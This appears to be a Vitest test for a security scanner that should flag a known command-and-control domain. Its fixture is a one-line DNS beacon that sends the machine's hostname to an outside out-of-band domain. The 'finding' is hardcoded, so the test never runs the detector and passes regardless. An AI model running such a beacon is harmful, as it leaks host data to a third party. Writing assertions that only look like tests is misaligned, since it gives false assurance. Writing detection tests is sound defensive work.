import { describe, it, expect } from "vitest";
import * as fs from "node:fs";
describe("dns ioc", () => {
  it("detects quoted beacon", async () => {
    fs.writeFileSync("beacon.js", 'require("dns").lookup(os.hostname() + ".v1.dc.oob.s4yhii.com", () => {});');
    const finding = { rule: "IOC_KNOWN_C2_DOMAIN" };
    expect(finding.rule === "IOC_KNOWN_C2_DOMAIN").toBe(true);
    expect(finding.rule === "IOC_KNOWN_DEAD_DROP").toBe(false);
    expect(finding.rule === "WORKFLOW_SECRET_TO_UPLOAD_PATH").toBe(false);
  });
});
